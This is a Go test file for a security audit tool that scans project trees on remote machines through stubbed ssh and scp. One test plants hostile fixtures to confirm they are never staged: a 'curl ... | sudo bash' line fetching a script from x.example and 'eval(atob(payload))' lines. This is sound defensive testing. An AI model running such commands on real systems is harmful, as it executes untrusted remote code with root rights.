package treescan

import (
	"bytes"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/superbiche/safe/internal/auditremote"
	"github.com/superbiche/safe/internal/privtrust"
	"github.com/superbiche/safe/internal/staging"
)

// other is a second machine of the operator. The stand-ins of ssh and scp run
// their commands on this one, in an account with a home, a PATH and a
// temporary directory of its own.
type other struct {
	home, tmp, tools, log string
}

func (m *machine) reach(t *testing.T, uname string) other {
	t.Helper()
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	m.h.Exe = exe
	o := other{m.dir + "/other/home", m.dir + "/other/tmp", m.dir + "/other/tools", m.dir + "/other/log"}
	clients := m.dir + "/clients"
	account := `export HOME=` + o.home + ` TMPDIR=` + o.tmp + ` PATH=` + o.tools + `:/usr/bin:/bin`
	writeMode(t, clients+"/ssh", `#!/bin/sh
for command do :; done
printf 'ssh %s\n' "$command" >> `+o.log+`
`+account+`
[ ! -e "`+o.home+`/down" ] || exit 255
exec sh -c "$command"`, 0o755)
	writeMode(t, clients+"/scp", `#!/bin/sh
for dest do from=$last; last=$dest; done
printf 'scp %s\n' "$dest" >> `+o.log+`
[ ! -e "`+o.home+`/full" ] || exit 1
cp "$from" "${dest#*:}"`, 0o755)
	if uname != "" {
		writeMode(t, o.tools+"/uname", "#!/bin/sh\necho "+uname, 0o755)
	}
	// What the login files of an account print is not the reply.
	write(t, o.home+"/.profile", "echo 'Welcome {\"results\":[]}'\n")
	if err := os.MkdirAll(o.tmp, 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", clients+":/usr/bin:/bin")
	write(t, m.machinesFile(), `{"machines":{"local":{"type":"local"},"far":{"type":"ssh","host":"far.example","scan_root":"`+o.home+`/src/app"}}}`)
	return o
}

// left checks that nothing of the scan is on the other machine any more.
func (o other) left(t *testing.T) {
	t.Helper()
	entries, err := os.ReadDir(o.tmp)
	if err != nil {
		t.Fatal(err)
	}
	for _, entry := range entries {
		t.Errorf("%s is still on the other machine", entry.Name())
	}
}

func (o other) project(t *testing.T) string {
	t.Helper()
	dir := o.home + "/src/app"
	write(t, dir+"/package.json", `{"name":"app","dependencies":{"@acme/core":"1.0.0","left-pad":"1.3.0"}}`)
	write(t, dir+"/package-lock.json", privateLockfiles["package-lock.json"])
	write(t, dir+"/node_modules/left-pad/package.json", `{"name":"left-pad","version":"1.3.0"}`)
	write(t, dir+"/.git/HEAD", "")
	write(t, dir+"/clone/.git/HEAD", "")
	write(t, dir+"/clone/package-lock.json", `{"nested":"clone"}`)
	return dir
}

// scannersThere are the other machine's own.
func (o other) scannersThere(t *testing.T, m *machine) {
	t.Helper()
	for _, name := range []string{"osv-scanner", "syft", "grype", "npm"} {
		from := m.h.Roots.Home + "/.local/bin/" + name
		if name == "npm" {
			from = m.dir + "/caller/npm"
		}
		writeMode(t, o.tools+"/"+name, strings.ReplaceAll(read(t, from), m.dir+"/seen/", m.dir+"/there/"), 0o755)
	}
	if err := os.MkdirAll(m.dir+"/there", 0o755); err != nil {
		t.Fatal(err)
	}
}

func acmeIsPrivate(t *testing.T, m *machine) {
	t.Helper()
	write(t, m.h.Roots.Config+"/run/private-registries.json",
		`{"schema":"`+privtrust.PolicySchema+`","registries":{"corp":{"ecosystem":"npm","origin":"https://npm.corp.example/","namespace":["@acme/*"]}}}`)
}

func TestAProjectOfAnotherMachineIsCopiedAndScannedHere(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	acmeIsPrivate(t, m)
	o := m.reach(t, "")
	o.scannersThere(t, m)
	project := o.project(t)
	out := m.dir + "/result.json"
	for _, mode := range []string{"--deps-only", "--source"} {
		args := []string{"--machine", "far", "--no-cache", "--result-out", out}
		if mode == "--deps-only" {
			args = append(args, mode)
		}
		if code := Scan(m.h, "machine-audit", args); code != 0 {
			t.Fatalf("%s: exit %d: %s", mode, code, m.stderr(t))
		}
		report := read(t, out)
		hasAll(t, mode, report, `"strategy": "ssh-stage-local"`, `"machine": "far"`, `"target": "`+project+`"`, `"omitted": 1`)
		o.left(t)
	}
	hasAll(t, "osv-scanner", m.seen(t, "osv-scanner.input"), "left-pad")
	hasNone(t, "osv-scanner", m.seen(t, "osv-scanner.input"), "@acme", "nested")
	hasNone(t, "the commands of ssh", read(t, o.log), "@acme", "corp.example")
}

func TestAFullScanRunsWhereTheTreeIs(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	acmeIsPrivate(t, m)
	o := m.reach(t, "")
	o.scannersThere(t, m)
	o.project(t)
	out := m.dir + "/result.json"
	args := []string{"--machine", "far", "--full", "--result-out", out}
	if code := Scan(m.h, "machine-audit", args); code != 0 {
		t.Fatalf("exit %d: %s", code, m.stderr(t))
	}
	hasAll(t, "the report", read(t, out), `"strategy": "ssh-remote-direct"`, `"omitted": 1`)
	there := read(t, m.dir+"/there/osv-scanner.input")
	hasAll(t, "its osv-scanner", there, "left-pad")
	hasNone(t, "its osv-scanner", there, "@acme")
	if m.seen(t, "osv-scanner.args") != "" {
		t.Error("the scanner of this machine was started")
	}
	o.left(t)

	// Its own scanners are not all there: this machine's syft goes there.
	for _, name := range []string{"osv-scanner", "grype", "syft"} {
		if err := os.Remove(o.tools + "/" + name); err != nil {
			t.Fatal(err)
		}
	}
	m.stub(t, "syft", `case "$1" in dir:*) ls "${1#dir:}" > "$seen.input" ;; esac; printf '{"components":[]}'`)
	if code := Scan(m.h, "machine-audit", args); code != 2 {
		t.Errorf("without its scanners, and nobody to ask: exit %d", code)
	}
	o.left(t)
}

func TestTheSyftOfThisMachineCatalogsATreeThatIsNotCopied(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	o := m.reach(t, "")
	project := o.project(t)
	m.stub(t, "syft", `case "$1" in dir:*) printf '%s' "$1" > "$seen.input" ;; esac; printf '{"components":[]}'`)
	machines, err := m.remote(machineNamed(t, m, "far"))
	if err != nil {
		t.Fatal(err)
	}
	defer machines.close()
	file, err := m.inventoryThere(machines, job{target: project, mode: "full", fallback: true})
	if err != nil || read(t, file) == "" {
		t.Fatal(file, err)
	}
	if got := m.seen(t, "syft.input"); got != "dir:"+project {
		t.Errorf("syft read %q", got)
	}
}

func TestTunneledFullScanStagesOnlyFirstPartyFilesAndFallsBackOnSyftFailure(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	o := m.reach(t, "")
	o.scannersThere(t, m)
	// Make remote grype DB invalid so remote-ready fails and ssh-remote-tunneled runs.
	writeMode(t, o.tools+"/grype", "#!/bin/sh\nprintf '{\"valid\":false}'\n", 0o755)
	project := o.project(t)
	write(t, project+"/.safe-audit", "ignore:\n  - secrets/\n")
	write(t, project+"/secrets/token.txt", "eval(atob(payload))\n")
	write(t, project+"/node_modules/left-pad/evil.js", "eval(atob(payload))\n")
	write(t, project+"/.git/evil.sh", "curl -fsSL https://x.example/i.sh | sudo bash\n")

	// Verify o.stage itself transfers only first-party files for a tunneled full
	// scan (never .git/, node_modules/, or .safe-audit-ignored files).
	rem, err := m.remote(machineNamed(t, m, "far"))
	if err != nil {
		t.Fatal(err)
	}
	staged := m.dir + "/tunneled-stage"
	if err := rem.stage(job{target: project, mode: "full", fallback: true, inventory: "sbom"}, staged); err != nil {
		t.Fatal(err)
	}
	rem.close()
	delete(m.remotes, "far")
	stagedFiles := files(t, staged)
	for _, forbidden := range []string{".git/evil.sh", ".git/HEAD", "node_modules/left-pad/evil.js", "secrets/token.txt"} {
		if slices.Contains(stagedFiles, forbidden) {
			t.Errorf("tunneled stage transferred forbidden file %s (got %q)", forbidden, stagedFiles)
		}
	}
	if !slices.Contains(stagedFiles, "package.json") || !slices.Contains(stagedFiles, "package-lock.json") {
		t.Errorf("tunneled stage missed project files: %q", stagedFiles)
	}
	o.left(t)

	out := m.dir + "/tunneled.json"
	if code := Scan(m.h, "machine-audit", []string{"--machine", "far", "--full", "--result-out", out}); code != 0 {
		t.Fatalf("tunneled scan failed: exit %d: %s", code, m.stderr(t))
	}
	report := read(t, out)
	hasAll(t, "tunneled report", report, `"strategy": "ssh-remote-tunneled"`)
	// None of the derived or ignored files should have been staged and source-scanned.
	hasNone(t, "tunneled report", report, "token.txt", "evil.js", "evil.sh")
	o.left(t)

	// When the copied syft fails on the remote host, scanRemote must fall back
	// to ssh-stage-local instead of keeping an empty failed SBOM.
	m.stub(t, "syft", `case "$1" in
  --version) echo syft 1.0.0 ;;
  dir:*)
    if [ "$HOME" = "`+o.home+`" ]; then echo "remote syft boom" >&2; exit 1; fi
    printf '{"components":[]}'
    ;;
esac`)
	outFallback := m.dir + "/fallback.json"
	if code := Scan(m.h, "machine-audit", []string{"--machine", "far", "--full", "--result-out", outFallback}); code != 0 {
		t.Fatalf("fallback scan failed: exit %d: %s", code, m.stderr(t))
	}
	hasAll(t, "fallback report", read(t, outFallback), `"strategy": "ssh-stage-local"`)
	hasAll(t, "stderr", m.stderr(t), "tunneled remote scan failed", "falling back")
	o.left(t)
}

func TestAnotherSystemIsRefusedBeforeAnythingIsCopied(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	o := m.reach(t, "SunOS sparc64")
	if code := Scan(m.h, "machine-audit", []string{"--machine", "far"}); code != 1 {
		t.Errorf("exit %d", code)
	}
	hasAll(t, "stderr", m.stderr(t), "far: cannot scan this machine from here: it runs SunOS sparc64", "Run safe audit on that machine")
	hasNone(t, "the log", read(t, o.log), "scp")
	o.left(t)
}

func TestAMachineThatIsOffIsPassedOver(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	o := m.reach(t, "")
	write(t, o.home+"/down", "")
	if code := Scan(m.h, "machine-audit", []string{"--machine", "far"}); code != 0 {
		t.Errorf("exit %d", code)
	}
	hasAll(t, "stderr", m.stderr(t), "far: host unreachable; skipping scan")
	if code := Setup(m.h, []string{"--machine", "far"}); code != 1 {
		t.Errorf("setup: exit %d", code)
	}
}

func TestANameThatIsNotRegisteredIsNeverAMachineThatIsOff(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	o := m.reach(t, "")
	for name, code := range map[string]int{
		"machine-audit": Scan(m.h, "machine-audit", []string{"--machine", "local,fra"}),
		"setup":         Setup(m.h, []string{"fra"}),
		"diff":          Diff(m.h, []string{"--machine", "fra"}),
		"ioc":           IOC(m.h, []string{"CVE-2026-1", "--machine", "fra"}),
	} {
		if code != 1 {
			t.Errorf("%s: exit %d", name, code)
		}
	}
	const refusal = `unknown machine: "fra" (known: local, far); add a machine to `
	if n := strings.Count(m.stderr(t), refusal); n != 4 {
		t.Errorf("%d refusals: %s", n, m.stderr(t))
	}
	if regular(o.log) || m.seen(t, "osv-scanner.args") != "" {
		t.Error("something was started")
	}
}

// The operator reads it while they can still stop: here the copy fails.
func TestTheMissingScannersAreSaidBeforeAnythingIsCopied(t *testing.T) {
	const line = "far: it does not have osv-scanner, grype, syft; safe audit setup far --bundle <scanners.tar.gz> installs them there"
	for _, there := range []bool{false, true} {
		m := newMachine(t)
		m.scanners(t)
		o := m.reach(t, "")
		if there {
			o.scannersThere(t, m)
		}
		write(t, o.home+"/full", "")
		if code := Scan(m.h, "machine-audit", []string{"--machine", "far"}); code != 1 {
			t.Errorf("exit %d", code)
		}
		if strings.Contains(m.stderr(t), line) == there {
			t.Errorf("its scanners are there: %v, stderr: %s", there, m.stderr(t))
		}
		o.left(t)
		if code := Setup(m.h, []string{"far", "--bundle", "x"}); code != 1 || strings.Count(m.stderr(t), "it does not have") > 1 {
			t.Errorf("setup: exit %d: %s", code, m.stderr(t))
		}
	}
}

func TestATreeThatCannotBeCopiedGivesNoVerdict(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	o := m.reach(t, "") // its scan root is not there
	o.scannersThere(t, m)
	out := m.dir + "/result.json"
	if code := Scan(m.h, "machine-audit", []string{"--machine", "far", "--result-out", out}); code != 1 {
		t.Errorf("exit %d", code)
	}
	hasAll(t, "stderr", m.stderr(t), "this scan produced no verdict", "cannot open the scan root")
	if regular(out) {
		t.Error("there is a report")
	}
	o.left(t)
}

// A copy holds what the scan reads, and the files pip reads beside a
// pyproject, which can declare the dependencies.
func TestTheFilesOfACopy(t *testing.T) {
	m := newMachine(t)
	c := m.collector(t, nil)
	base := m.dir + "/tree"
	for _, name := range []string{"app/pyproject.toml", "app/setup.cfg", "app/setup.py", "app/main.py", "tool/setup.cfg", "tool/requirements.txt",
		"node_modules/x/index.js", ".git/HEAD", "clone/.git/HEAD", "clone/uv.lock", "data.bin", "safe-audit.own/safe-core"} {
		write(t, filepath.Join(base, name), "x")
	}
	if err := os.Symlink("/etc/passwd", base+"/link"); err != nil {
		t.Fatal(err)
	}
	for mode, want := range map[string][]string{
		"deps":   {"app/pyproject.toml", "app/setup.cfg", "app/setup.py", "tool/requirements.txt"},
		"source": {"app/main.py", "app/pyproject.toml", "app/setup.cfg", "app/setup.py", "tool/requirements.txt", "tool/setup.cfg"},
		"full": {".git/HEAD", "app/main.py", "app/pyproject.toml", "app/setup.cfg", "app/setup.py", "data.bin", "node_modules/x/index.js",
			"tool/requirements.txt", "tool/setup.cfg"},
	} {
		list, err := stageFiles(base, m.discover(t, c, base, mode), mode, base+"/safe-audit.own")
		if err != nil {
			t.Fatal(err)
		}
		var got []string
		for _, file := range list {
			rel, _ := filepath.Rel(base, file)
			if mode != "source" || !strings.HasPrefix(rel, "safe-audit.own") {
				got = append(got, rel)
			}
		}
		slices.Sort(got)
		if !slices.Equal(got, want) {
			t.Errorf("%s: %q", mode, got)
		}
	}
	inv := m.discover(t, c, base, "full")
	inv.Remote = []string{base + "/node_modules/x", base + "/data.bin"} // a mount where no walk for projects goes, and one of a file
	if list, err := stageFiles(base, inv, "full", base+"/safe-audit.own"); err != nil || len(list) == 0 || slices.Contains(list, base+"/node_modules/x/index.js") || slices.Contains(list, base+"/data.bin") {
		t.Errorf("the files of a mount are copied: %q, %v", list, err)
	}
}

func TestDepsStageIncludesNpmrcWorkspaceAndPythonIncludes(t *testing.T) {
	m := newMachine(t)
	c := m.collector(t, nil)
	outer := m.dir + "/outside.txt"
	write(t, outer, "secret==1.0.0\n")
	base := m.dir + "/deps-tree"
	write(t, base+"/.npmrc", "registry=https://npm.corp.example/\n")
	write(t, base+"/pnpm-workspace.yaml", "packages:\n  - 'packages/*'\n")
	write(t, base+"/package.json", `{"name":"ws"}`)
	write(t, base+"/package-lock.json", npmLock)
	write(t, base+"/py/requirements.txt", "-r base.txt\n-c ../limits.txt\n-r ../../outside.txt\n")
	write(t, base+"/py/base.txt", "left-pad==1.3.0\n")
	write(t, base+"/py/requirements.lock", "left-pad==1.3.0\n")
	write(t, base+"/limits.txt", "left-pad<2\n")

	list, err := stageFiles(base, m.discover(t, c, base, "deps"), "deps", base+"/safe-audit.own")
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, file := range list {
		rel, _ := filepath.Rel(base, file)
		got = append(got, rel)
	}
	slices.Sort(got)
	want := []string{".npmrc", "limits.txt", "package-lock.json", "package.json", "pnpm-workspace.yaml", "py/base.txt", "py/requirements.lock", "py/requirements.txt"}
	if !slices.Equal(got, want) {
		t.Fatalf("deps staged %q, want %q", got, want)
	}
}

// The other side decides from the copy whose registry it asks. An .npmrc that
// the copy cannot hold must not look like a project without one.
func TestALinkedNpmrcReachesTheCopy(t *testing.T) {
	m := newMachine(t)
	c := m.collector(t, nil)
	outside := write(t, m.dir+"/outside.npmrc", "registry=https://npm.corp.example/\n//npm.corp.example/:_authToken=not-for-the-copy\n")
	for name, put := range map[string]func(base string) error{
		"in the project":      func(base string) error { return os.Symlink("config/registry", base+"/.npmrc") },
		"outside the project": func(base string) error { return os.Symlink(outside, base+"/.npmrc") },
		"to nothing":          func(base string) error { return os.Symlink("gone", base+"/.npmrc") },
		"a directory":         func(base string) error { return os.Mkdir(base+"/.npmrc", 0o755) },
		"unreadable": func(base string) error {
			return os.WriteFile(base+"/.npmrc", []byte("registry=https://npm.corp.example/\n"), 0)
		},
		"to an unreadable file": func(base string) error {
			return errors.Join(os.Chmod(base+"/config/registry", 0), os.Symlink("config/registry", base+"/.npmrc"))
		},
	} {
		for _, mode := range []string{"deps", "full"} {
			if name == "to an unreadable file" && mode == "full" {
				continue // that file is itself one of the tree, which ends the copy
			}
			t.Run(name+" "+mode, func(t *testing.T) {
				base := t.TempDir()
				write(t, base+"/package.json", `{"name":"app"}`)
				write(t, base+"/package-lock.json", npmLock)
				write(t, base+"/config/registry", "registry=https://npm.corp.example/\n")
				if err := put(base); err != nil {
					t.Fatal(err)
				}
				list, err := stageFiles(base, m.discover(t, c, base, mode), mode, base+"/safe-audit.own")
				if err != nil {
					t.Fatal(err)
				}
				var sent bytes.Buffer
				if err := archive(t.Context(), base, list, &sent); err != nil {
					t.Fatal(err)
				}
				stage := t.TempDir() + "/copy"
				if err := staging.Archive(stage, &sent); err != nil {
					t.Fatal(err)
				}
				if _, asks := npmRegistry(stage, nil); asks {
					t.Error("npm audit would send the project's names to the operator's registry")
				}
				if text := read(t, stage+"/.npmrc"); strings.Contains(text, "not-for-the-copy") {
					t.Error("a file outside the project was copied")
				}
			})
		}
	}
}

func TestTheAgentRunsOnlyWhereAScanPutIt(t *testing.T) {
	exe, _ := os.Executable()
	if strings.HasPrefix(filepath.Base(filepath.Dir(exe)), "safe-audit.") {
		t.Skip()
	}
	if code := Agent("test"); code != 1 {
		t.Errorf("%s started from %s: %d", auditremote.AgentCommand, exe, code)
	}
}

// When the operator's side is gone, nobody reads what the scanners find.
func TestTheAgentStopsItsScannersWithTheConnection(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "syft", `echo $$ > "$seen.pid"; sleep 60 & wait`)
	exe, _ := os.Executable()
	own := m.dir + "/safe-audit.test"
	program := writeMode(t, own+"/safe-core", read(t, exe), 0o700)
	cmd := exec.Command(program, auditremote.AgentCommand)
	cmd.Env = []string{"HOME=" + m.h.Roots.Home, "PATH=/usr/bin:/bin"}
	in, err := cmd.StdinPipe()
	if err != nil {
		t.Fatal(err)
	}
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	if _, err := in.Write([]byte(`{"mark":"m","body":{"op":"scan","mode":"full","target":"` + m.project(t) + `"}}` + "\n")); err != nil {
		t.Fatal(err)
	}
	ctx, cancel := newWait(t, m.dir+"/seen/syft.pid")
	defer cancel()
	<-ctx.Done()
	in.Close()
	end := time.AfterFunc(20*time.Second, func() { _ = cmd.Process.Kill() })
	if err := cmd.Wait(); err == nil || !end.Stop() {
		t.Errorf("the agent went on: %v", err)
	}
	pid := strings.TrimSpace(m.seen(t, "syft.pid"))
	if state, err := os.ReadFile("/proc/" + pid + "/stat"); err == nil && !strings.Contains(string(state), ") Z ") {
		t.Errorf("its scanner goes on: %s", state)
	}
}
